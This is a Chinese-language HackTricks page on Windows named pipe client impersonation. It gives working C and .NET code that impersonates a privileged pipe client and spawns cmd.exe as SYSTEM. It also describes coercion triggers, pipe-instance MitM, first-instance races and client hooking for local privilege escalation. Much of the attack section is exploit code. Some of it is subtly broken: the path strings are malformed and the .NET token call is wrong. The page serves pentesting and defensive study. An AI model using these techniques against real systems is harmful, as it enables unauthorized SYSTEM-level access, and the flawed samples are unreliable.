# <span class="translation-source-anchor" id="named-pipe-client-impersonation"></span>命名管道客户端模拟

{{#include ../../banners/hacktricks-training.md}}

命名管道客户端模拟是一种本地权限提升原语，它允许命名管道服务器线程采用连接到该服务器的客户端的安全上下文。实际上，能够以 SeImpersonatePrivilege 运行代码的攻击者，可以诱使特权客户端（例如 SYSTEM 服务）连接到攻击者控制的管道，并调用 ImpersonateNamedPipeClient， 将由此得到的令牌复制为主令牌，并以该客户端的身份（通常是 NT AUTHORITY\SYSTEM）启动进程。<sup>[[2]](#references)</sup>

本页重点介绍核心技术。有关诱使 SYSTEM 连接到你的管道的端到端漏洞利用链，请参阅下文列出的 Potato 系列页面。

## <span class="translation-source-anchor" id="tldr"></span>简而言之
- 创建命名管道：\\。\pipe\<random>，并等待连接。
- 诱使特权组件连接到该管道（spooler/DCOM/EFSRPC 等）。
- 从管道中至少读取一条消息，然后调用 ImpersonateNamedPipeClient。
- 从当前线程打开模拟令牌，调用 DuplicateTokenEx(TokenPrimary)，再调用 CreateProcessWithTokenW/CreateProcessAsUser 来启动 SYSTEM 进程。<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="requirements-and-key-apis"></span>要求和关键 API
- 调用进程/线程通常需要的权限：
  - SeImpersonatePrivilege，用于成功模拟连接的客户端以及使用 CreateProcessWithTokenW。
  - 或者，在模拟 SYSTEM 后，可以使用 CreateProcessAsUser；这可能需要 SeAssignPrimaryTokenPrivilege 和 SeIncreaseQuotaPrivilege（模拟 SYSTEM 时即可满足这些要求）。
- 使用的核心 API：<sup>[[1]](#references)[[4]](#references)</sup>
  - CreateNamedPipe / ConnectNamedPipe
  - ReadFile/WriteFile（模拟前必须至少读取一条消息）
  - ImpersonateNamedPipeClient 和 RevertToSelf
  - OpenThreadToken、DuplicateTokenEx(TokenPrimary)
  - CreateProcessWithTokenW 或 CreateProcessAsUser
- 模拟级别：若要在本地执行有效操作，客户端必须允许 SecurityImpersonation（许多本地 RPC/命名管道客户端的默认设置）。客户端打开管道时，可以通过 SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION 降低此级别。<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="minimal-win32-workflow-c"></span>最简 Win32 工作流程（C）
```c
// Minimal skeleton (no error handling hardening for brevity)
#include <windows.h>
#include <stdio.h>

int main(void) {
    LPCSTR pipe = "\\\\.\\pipe\\evil";
    HANDLE hPipe = CreateNamedPipeA(
        pipe,
        PIPE_ACCESS_DUPLEX,
        PIPE_TYPE_MESSAGE | PIPE_READMODE_MESSAGE | PIPE_WAIT,
        1, 0, 0, 0, NULL);

    if (hPipe == INVALID_HANDLE_VALUE) return 1;

    // Wait for privileged client to connect (see Triggers section)
    if (!ConnectNamedPipe(hPipe, NULL)) return 2;

    // Read at least one message before impersonation
    char buf[4]; DWORD rb = 0; ReadFile(hPipe, buf, sizeof(buf), &rb, NULL);

    // Impersonate the last message sender
    if (!ImpersonateNamedPipeClient(hPipe)) return 3; // ERROR_CANNOT_IMPERSONATE==1368

    // Extract and duplicate the impersonation token into a primary token
    HANDLE impTok = NULL, priTok = NULL;
    if (!OpenThreadToken(GetCurrentThread(), TOKEN_ALL_ACCESS, FALSE, &impTok)) return 4;
    if (!DuplicateTokenEx(impTok, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &priTok)) return 5;

    // Spawn as the client (often SYSTEM). CreateProcessWithTokenW requires SeImpersonatePrivilege.
    STARTUPINFOW si = { .cb = sizeof(si) }; PROCESS_INFORMATION pi = {0};
    if (!CreateProcessWithTokenW(priTok, LOGON_NETCREDENTIALS_ONLY,
                                 L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL,
                                 0, NULL, NULL, &si, &pi)) {
        // Fallback: CreateProcessAsUser after you already impersonated SYSTEM
        CreateProcessAsUserW(priTok, L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL,
                             NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);
    }

    RevertToSelf(); // Restore original context
    return 0;
}
```
Notes:
- 如果 ImpersonateNamedPipeClient 返回 ERROR_CANNOT_IMPERSONATE (1368)，请确保先从管道读取数据，并确认客户端没有将模拟级别限制为 Identification。
- 建议使用 DuplicateTokenEx，并指定 SecurityImpersonation 和 TokenPrimary，以创建适用于创建进程的主令牌。

## <span class="translation-source-anchor" id="net-quick-example"></span>.NET 快速示例
在 .NET 中，NamedPipeServerStream 可通过 RunAsClient 模拟客户端。开始模拟后，复制线程令牌并创建进程。
```csharp
using System; using System.IO.Pipes; using System.Runtime.InteropServices; using System.Diagnostics;
class P {
  [DllImport("advapi32", SetLastError=true)] static extern bool OpenThreadToken(IntPtr t, uint a, bool o, out IntPtr h);
  [DllImport("advapi32", SetLastError=true)] static extern bool DuplicateTokenEx(IntPtr e, uint a, IntPtr sd, int il, int tt, out IntPtr p);
  [DllImport("advapi32", SetLastError=true, CharSet=CharSet.Unicode)] static extern bool CreateProcessWithTokenW(IntPtr hTok, int f, string app, string cmd, int c, IntPtr env, string cwd, ref ProcessStartInfo si, out Process pi);
  static void Main(){
    using var s = new NamedPipeServerStream("evil", PipeDirection.InOut, 1);
    s.WaitForConnection();
    // Ensure client sent something so the token is available
    s.RunAsClient(() => {
      IntPtr t; if(!OpenThreadToken(Process.GetCurrentProcess().Handle, 0xF01FF, false, out t)) return; // TOKEN_ALL_ACCESS
      IntPtr p; if(!DuplicateTokenEx(t, 0xF01FF, IntPtr.Zero, 2, 1, out p)) return; // SecurityImpersonation, TokenPrimary
      var psi = new ProcessStartInfo("C\\Windows\\System32\\cmd.exe");
      Process pi; CreateProcessWithTokenW(p, 2, null, null, 0, IntPtr.Zero, null, ref psi, out pi);
    });
  }
}
```

## <span class="translation-source-anchor" id="common-triggerscoercions-to-get-system-to-your-pipe"></span>将 SYSTEM 引导至你的管道的常见触发方式/诱导手段
这些技术会诱使特权服务连接到你的命名管道，从而让你模拟它们：
- Print Spooler RPC 触发方式（PrintSpoofer）
- DCOM 激活/NTLM 反射变体（RoguePotato/JuicyPotato[NG]、GodPotato）
- EFSRPC 管道（EfsPotato/SharpEfsPotato）

详细用法和兼容性请见：

-
{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}
-
{{#ref}}
juicypotato.md
{{#endref}}

如果你只需要一个完整示例，了解如何构建管道并通过服务触发来模拟身份、生成 SYSTEM 进程，请参见：

-
{{#ref}}
from-high-integrity-to-system-with-name-pipes.md
{{#endref}}
-
{{#ref}}
service-triggers.md
{{#endref}}

## <span class="translation-source-anchor" id="named-pipe-ipc-abuse--mitm-acls-first-instance-races-client-hooking"></span>命名管道 IPC 滥用与中间人攻击（ACL、首实例竞态、客户端挂钩）

当特权服务与低权限进程通过 `\\.\pipe\...` 通信时，应将该管道视为与其他不可信 IPC 边界一样。除了经典的服务器端模拟身份，薄弱的管道 ACL、不安全的创建标志以及客户端的信任决策，都可能成为本地提权原语。<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="enumerate-candidate-pipes-first"></span>先枚举候选管道
- 使用 PowerShell 快速列出管道：`Get-ChildItem \\.\pipe\`
- Sysinternals `pipelist64.exe` 有助于查看实例数量和单实例管道。
- 优先关注由以 `SYSTEM` 身份运行的服务使用的名称，尤其是辅助程序、更新程序、启动器和 UI 代理。

### <span class="translation-source-anchor" id="mitm-via-permissive-dacls-and-extra-pipe-instances"></span>利用宽松 DACL 和额外管道实例进行中间人攻击
- 任何能够与特权服务器通信的进程，本来就可以对其协议进行模糊测试，并搜寻特权操作。<sup>[[7]](#references)</sup>
- 更值得关注的情况是，DACL 授予了管道对象 `FILE_GENERIC_WRITE`/`GENERIC_WRITE` 权限。在命名管道上，这会隐式包含 `FILE_CREATE_PIPE_INSTANCE`（`FILE_APPEND_DATA` 共用同一位），因此攻击者可以创建一个同名的服务器实例。
- 由于实例按 FIFO 顺序匹配，攻击者创建的实例与合法实例可能交错出现：使用 `CreateNamedPipe` 创建一个恶意实例，然后用 `CreateFile` 打开同名管道，并等待真实客户端连接到恶意服务器实例。
- 结果：无需控制原始服务器进程，即可观察、修改、中继或使特权 IPC 失步。

### <span class="translation-source-anchor" id="first-instance-race-on-pipe-security-descriptors"></span>管道安全描述符的首实例竞态
- 只有在创建某个管道名称的第一个实例时，`lpSecurityAttributes` 才会定义 DACL。<sup>[[4]](#references)[[7]](#references)</sup>
- 如果特权服务启动较晚，且未使用 `FILE_FLAG_FIRST_PIPE_INSTANCE`，攻击者就可以用宽松的 DACL 预先创建该管道名称，然后让服务在攻击者选择的安全上下文中创建后续实例。
- 这会让服务启动变成一场竞速：抢先创建第一个实例，然后利用被削弱的 ACL 连接后续客户端或对其实施中间人攻击。
- 给防御者的缓解措施，也是攻击者的重要检查点：检查 `CreateNamedPipe(..., dwOpenMode, ...)` 是否包含 `FILE_FLAG_FIRST_PIPE_INSTANCE`。如果没有，就测试能否在服务启动前预先创建管道。

### <span class="translation-source-anchor" id="pidsignature-checks-are-hardening-not-a-boundary"></span>PID/签名检查属于加固措施，而非安全边界
- 有些产品会尝试通过检查连接客户端的 `GetNamedPipeClientProcessId`、进程映像路径或 Authenticode 签名者来限制访问。<sup>[[7]](#references)</sup>
- 但这种做法只在你注入合法客户端之前有效：一旦进入受信任进程，你就拥有服务器所预期的确切 PID、映像和签名上下文。
- 对于桌面应用拆分架构，向低权限 UI/辅助进程中注入通常比直接攻击 `SYSTEM` 服务更容易。

### <span class="translation-source-anchor" id="hook-the-client-according-to-its-io-model"></span>根据客户端的 I/O 模型挂钩
- 同步 I/O：在系统调用读取缓冲区之前拦截 `NtWriteFile`，并在 `NtReadFile` 返回后检查/修补数据。<sup>[[7]](#references)</sup>
- 重叠 I/O：保存 `NtReadFile` 中出现的 `OVERLAPPED`/`IoStatusBlock`，然后在 `GetOverlappedResult` 返回或相关等待完成后检查缓冲区。
- 完成端口：`GetQueuedCompletionStatus` 会调用到 `NtRemoveIoCompletion`；返回的 `ApcContext` 会关联到原始读取所用的 `OVERLAPPED`，这正是找到已填充缓冲区的切入点。
- 完成例程（`ReadFileEx`）：完成回调会以 APC 的形式传递。如果要篡改返回数据或注入合成回复，请挂钩实际的完成例程；若要自定义注入，则使用只有一个参数的 `QueueUserAPC` 分发器来重构该例程预期的 3 个参数。<sup>[[5]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="tooling-notes"></span>工具说明
- [pipetap](https://sensepost.com/blog/2025/pipetap-a-windows-named-pipe-proxy-tool/)通过注入的辅助 DLL 代理命名管道流量，并提供类似 Burp 的编辑/重放工作流。<sup>[[6]](#references)</sup>
- [thats_no_pipe](https://github.com/synacktiv/thats_no_pipe)采用基于 Frida 的方法，重点挂钩 `NtReadFile`/`NtWriteFile`，以及上述异步/完成处理切入点，然后将流量转发到基于 WebSocket 的编辑工作流。<sup>[[7]](#references)[[8]](#references)</sup>

```bash
pip install pipetap
```

```python
import pipetap
client = pipetap.Client(("127.0.0.1", 47001))
client.write(b"OP\x00\x01...")
```

### <span class="translation-source-anchor" id="operational-considerations"></span>操作注意事项
- 命名管道延迟很低；编辑缓冲区时长时间停顿可能导致脆弱的服务死锁。<sup>[[7]](#references)</sup>
- 由重叠 I/O/完成端口/APC 驱动的客户端，需要采用不同于简单 `ReadFile`/`WriteFile` 分流的挂钩方式。
- 向受信任客户端注入会留下明显痕迹，通常最好仅用于漏洞利用开发、协议逆向或本地实验室模糊测试。

## <span class="translation-source-anchor" id="troubleshooting-and-gotchas"></span>故障排除与注意事项
- 调用 ImpersonateNamedPipeClient 前，必须至少从管道读取一条消息；否则会收到 ERROR_CANNOT_IMPERSONATE（1368）。<sup>[[1]](#references)</sup>
- 如果客户端使用 SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION 进行连接，服务器就无法完全模拟该客户端；请通过 GetTokenInformation(TokenImpersonationLevel) 检查令牌的模拟级别。<sup>[[3]](#references)</sup>
- CreateProcessWithTokenW 要求调用方具有 SeImpersonatePrivilege。如果因 ERROR_PRIVILEGE_NOT_HELD（1314）而失败，请在已模拟 SYSTEM 后使用 CreateProcessAsUser。
- 如果要加固管道，请确保其安全描述符允许目标服务连接；默认情况下，\\.\pipe 下的管道会根据服务器的 DACL 设置访问权限。<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Windows：ImpersonateNamedPipeClient 文档](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-impersonatenamedpipeclient)
- [2] [ired.team：Windows 命名管道权限提升](https://ired.team/offensive-security/privilege-escalation/windows-namedpipes-privilege-escalation)
- [3] [Microsoft：命名管道安全性和访问权限](https://learn.microsoft.com/en-us/windows/win32/ipc/named-pipe-security-and-access-rights)
- [4] [Microsoft：CreateNamedPipe 函数](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createnamedpipea)
- [5] [Microsoft：使用完成例程的命名管道服务器](https://learn.microsoft.com/en-us/windows/win32/ipc/named-pipe-server-using-completion-routines)
- [6] [pipetap – Windows 命名管道代理工具](https://sensepost.com/blog/2025/pipetap-a-windows-named-pipe-proxy-tool/)
- [7] [Synacktiv：挂钩 Windows 命名管道](https://www.synacktiv.com/en/publications/hooking-windows-named-pipes.html)
- [8] [Synacktiv：thats_no_pipe](https://github.com/synacktiv/thats_no_pipe)

{{#include ../../banners/hacktricks-training.md}}
